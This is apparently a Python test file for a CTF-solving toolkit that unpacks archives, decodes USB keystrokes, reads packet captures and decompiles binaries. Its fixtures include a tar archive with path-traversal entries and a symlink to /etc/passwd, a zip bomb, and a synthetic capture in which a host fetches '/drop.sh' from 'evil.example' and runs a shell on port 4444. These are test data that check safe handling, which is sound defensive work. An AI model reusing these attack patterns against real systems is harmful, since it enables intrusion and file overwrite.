"""The CTF solver's first look (ctfkit/look.py): whole sources, unpacked archives, decompiled programs, captures taken apart."""
import gzip
import io
import os
import shutil
import struct
import subprocess
import sys
import tarfile
import tempfile
import unittest
import zipfile
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "src"))
import ctfagent
import ctfengine
from ctfkit import look

SANDBOX = ctfengine.sandbox_capabilities().get("os_namespace_sandbox")


def packet(src, dst, sport, dport, seq, data):
    """An Ethernet frame with one TCP segment."""
    ip = lambda a: bytes(map(int, a.split(".")))
    tcp = struct.pack(">HHIIBBHHH", sport, dport, seq, 1, 5 << 4, 0x18, 8192, 0, 0) + data
    head = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp), 1, 0, 64, 6, 0, ip(src), ip(dst))
    return b"\x02" * 12 + b"\x08\x00" + head + tcp


def pcap(packets):
    out = struct.pack("<IHHiIII", 0xa1b2c3d4, 2, 4, 0, 0, 65535, 1)
    for n, p in enumerate(packets):
        out += struct.pack("<IIII", 1_700_000_000 + n, 0, len(p), len(p)) + p
    return out


class Look(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.dir = os.path.join(self.tmp.name, "work")
        os.makedirs(self.dir)

    def file(self, name, data):
        with open(os.path.join(self.dir, name), "wb") as fh:
            fh.write(data if isinstance(data, bytes) else data.encode())
        return name

    def look(self, *names):
        r = subprocess.run([sys.executable, "-B", "-m", "ctfkit.look", *names], cwd=self.dir, capture_output=True, text=True, timeout=60,
                           env=dict(os.environ, PYTHONPATH=os.path.join(ROOT, "src")))
        self.assertEqual(r.returncode, 0, r.stderr)
        return r.stdout

    def test_a_source_file_is_shown_whole_and_a_long_line_by_its_ends(self):
        src = "import os\n" + "\n".join(f"x{i} = {i} * 7" for i in range(200)) + "\nprint('the end')\n"
        out = self.look(self.file("chal.py", src), self.file("output.txt", "c = " + "7" * 20_000 + "9\nn = 5\n"), self.file("empty", b""))
        self.assertIn(src.strip(), out)
        self.assertIn("more characters in this line", out)
        self.assertIn("79\nn = 5", out)
        self.assertIn("empty (0 bytes)", out)

    def test_modules_that_are_not_here_are_named(self):
        self.file("helper.py", "x = 1\n")
        out = self.look(self.file("chal.py", "import os, helper\nfrom secret import FLAG\nimport no_such_module_9.sub\n"))
        self.assertIn("chal.py (70 bytes) [Imported but not here: no_such_module_9, secret]", out)

    def test_an_archive_is_unpacked_and_its_sources_are_shown_but_not_the_libraries(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as z:
            z.writestr("web/app.py", "from flask import Flask\nSECRET = 'abc'\n")
            z.writestr("web/node_modules/x/index.js", "junk = 1")
            z.writestr("web/static/a.min.js", "min = 1")
            z.writestr("web/Dockerfile", "FROM python:3\nCMD python app.py\n")
            z.writestr("web/inner.zip", b"")
        out = self.look(self.file("dist.zip", buf.getvalue()))
        self.assertIn("Unpacked to /work/found/dist.zip", out)
        self.assertIn("SECRET = 'abc'", out)
        self.assertIn("CMD python app.py", out)
        self.assertNotIn("junk = 1", out)
        self.assertNotIn("min = 1", out)

    def test_nothing_in_an_archive_lands_outside_its_folder(self):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as t:
            for name in ("../../evil.txt", "/abs/evil.txt", "ok/good.txt"):
                info = tarfile.TarInfo(name)
                info.size = 4
                t.addfile(info, io.BytesIO(b"text"))
            link = tarfile.TarInfo("ok/link")
            link.type, link.linkname = tarfile.SYMTYPE, "/etc/passwd"
            t.addfile(link)
        self.look(self.file("a.tar.gz", buf.getvalue()))
        have = [os.path.relpath(os.path.join(d, f), self.tmp.name) for d, _, fs in os.walk(self.tmp.name) for f in fs]
        self.assertEqual(sorted(have), ["work/a.tar.gz", "work/found/a.tar.gz/abs/evil.txt", "work/found/a.tar.gz/evil.txt", "work/found/a.tar.gz/ok/good.txt"])

    def test_a_small_archive_does_not_fill_the_disk(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            for i in range(6):
                z.writestr(f"zeros{i}", b"\0" * 1_000_000)
        cwd = os.getcwd()
        self.addCleanup(os.chdir, cwd)
        os.chdir(self.dir)
        with mock.patch.object(look, "MOST", 2_500_000), mock.patch.object(look, "TAKEN", [0]):
            said, out = look.unpack("z.zip", buf.getvalue())
        self.assertEqual(len(out), 2)

    def test_odd_files_cost_only_their_own_part(self):
        out = self.look(self.file("one.txt.gz", gzip.compress(b"packed words")), self.file("broken.zip", b"PK\x03\x04nothing"),
                        self.file("noise", bytes(range(256)) * 4), self.file("plain.txt", "still here"))
        for words in ("packed words", "a broken ZIP", "still here", "00 01 02 03"):
            self.assertIn(words, out)

    def test_the_part_that_matters_comes_out_of_a_long_source(self):
        filler = "\n\n".join(f"void draw_window_{i}() {{\n  paint({i});\n  move({i});\n}}" for i in range(900))
        code = filler[:20_000] + "\n\nstring Decrypt(string c) {\n  var key = \"s3cr3t\"; aes.Key = key; return check(c);\n}\n\n" + filler[20_000:]
        got = look.gist(code, 6000)
        self.assertLess(len(got), 6500)
        self.assertIn("aes.Key = key", got)
        self.assertTrue(got.startswith("void draw_window_0()"))

    def test_what_was_typed_on_a_usb_keyboard(self):
        def press(key, shift=0):
            return [bytes([shift, 0, key, 0, 0, 0, 0, 0]), bytes(8)]
        reports = sum((press(*k) for k in ((9,), (15,), (4,), (10,), (47, 2), (4,), (5,), (42,), (48, 2))), [])
        self.assertEqual(look.typed(reports), "flag{a}")
        self.assertEqual(look.typed([bytes(8), b"\x01\x02"]), "")

    @unittest.skipUnless(shutil.which("tshark"), "needs tshark")
    def test_a_capture_gives_its_files_and_its_conversations(self):
        a, b, inside = "10.0.0.1", "10.0.0.2", b"#!/bin/sh\necho stage two\n"
        web = b"HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n\r\n" % len(inside) + inside
        ask = b"GET /drop.sh HTTP/1.1\r\nHost: evil.example\r\n\r\n"
        out = self.look(self.file("c.pcap", pcap([
            packet(a, b, 40000, 80, 1, ask), packet(b, a, 80, 40000, 1, web),
            packet(a, b, 40001, 4444, 1, b"whoami\n"), packet(a, b, 40001, 4444, 1, b"whoami\n"), packet(b, a, 4444, 40001, 1, b"root\n")])))
        self.assertIn("GET evil.example /drop.sh", out)
        self.assertIn("echo stage two", out)                              # the file that was sent, read as well
        self.assertIn("> whoami\n", out)
        self.assertIn("< root\n", out)
        self.assertEqual(out.count("> whoami"), 1)                        # sent twice, said once
        with open(os.path.join(self.dir, "found/c.pcap/stream1_server.bin"), "rb") as fh:
            self.assertEqual(fh.read(), b"root\n")

    @unittest.skipUnless(shutil.which("r2") and shutil.which("gcc"), "needs radare2 and gcc")
    def test_a_program_is_read_from_main_on(self):
        self.file("p.c", '#include <stdio.h>\n#include <string.h>\nint win(void){puts("you got it");return 7;}\nint check(char*s){return strcmp(s,"open sesame")==0;}\n'
                         'int main(int c,char**v){if(c>1&&check(v[1]))puts("yes");return 0;}\n')
        subprocess.run(["gcc", "-O0", "-o", "p", "p.c"], cwd=self.dir, check=True)
        out = self.look("p")
        self.assertIn("open sesame", out)
        self.assertIn("you got it", out)                                  # nobody calls win(), and it is there all the same
        self.assertLess(out.index("main at"), out.index("check at"))
        self.assertNotIn("register_tm_clones", out)
        self.assertTrue(os.path.exists(os.path.join(self.dir, "found/p.c")))


@unittest.skipUnless(SANDBOX, "needs bubblewrap")
class InTheSolver(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        p = mock.patch.object(ctfengine, "RUNS_ROOT", self.tmp.name)
        p.start()
        self.addCleanup(p.stop)

    def brief(self, files, **kw):
        paths = []
        for name, data in files.items():
            paths.append(os.path.join(self.tmp.name, name))
            with open(paths[-1], "wb") as fh:
                fh.write(data)
        run = ctfengine.CTFRun("look", files=paths, **kw)
        with mock.patch.object(ctfagent, "lineup", lambda local=False: [("fake", "one")]):
            s = ctfagent.Solve(run)
        run.ingest(deep=False)
        s.first_look()
        s.handed_out()
        return s, s.brief()

    def test_the_brief_holds_the_source_and_no_noise(self):
        src = b"import random\nfrom secret import FLAG\nkey = random.randbytes(16)\nprint(bytes(a ^ b for a, b in zip(FLAG, key * 9)).hex())\n"
        _, brief = self.brief({"source.py": src}, category="crypto")
        for name in ("factor_from_digits(n, p, q, base): ", "padding_oracle(ct, ok, block, iv): ", "gf2(f, bits): "):
            self.assertIn(name, brief)
        self.assertIn(src.decode().strip(), brief)
        for junk in ("rot13", "binwalk", "ExifTool", "strings -n 6"):
            self.assertNotIn(junk, brief)

    def test_a_flag_in_zipped_source_is_a_placeholder_when_there_is_a_live_target(self):
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("app.py", "FLAG = 'HTB{l0cal_c0py_0nly}'\n" * 3)
        s, brief = self.brief({"dist.zip": buf.getvalue()}, category="web", target="127.0.0.1:1337")
        self.assertIn("HTB{l0cal_c0py_0nly}", brief)
        s.judge.output(brief)
        self.assertEqual(s.judge.check("HTB{l0cal_c0py_0nly}"), ("no", "it is in the files that came with the challenge; the real one is on the remote target."))


if __name__ == "__main__":
    unittest.main()
